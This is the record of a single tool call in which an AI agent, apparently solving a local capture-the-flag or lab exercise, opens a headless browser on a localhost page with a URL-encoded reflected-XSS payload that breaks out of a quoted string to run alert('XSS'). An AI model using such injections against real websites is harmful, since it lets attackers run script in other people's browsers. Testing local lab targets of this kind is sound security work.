# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 弹窗确认; 无X server改headless=yes, 仍失败则eval检测","directly_call_identifier":"browser_open_headless_xss","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":15,"url":"http://127.0.0.1:32881/page?name=%5C%22%3Balert(%60%5Cx58%5Cx53%5Cx53%60)%3B%2F%2F"}}
```

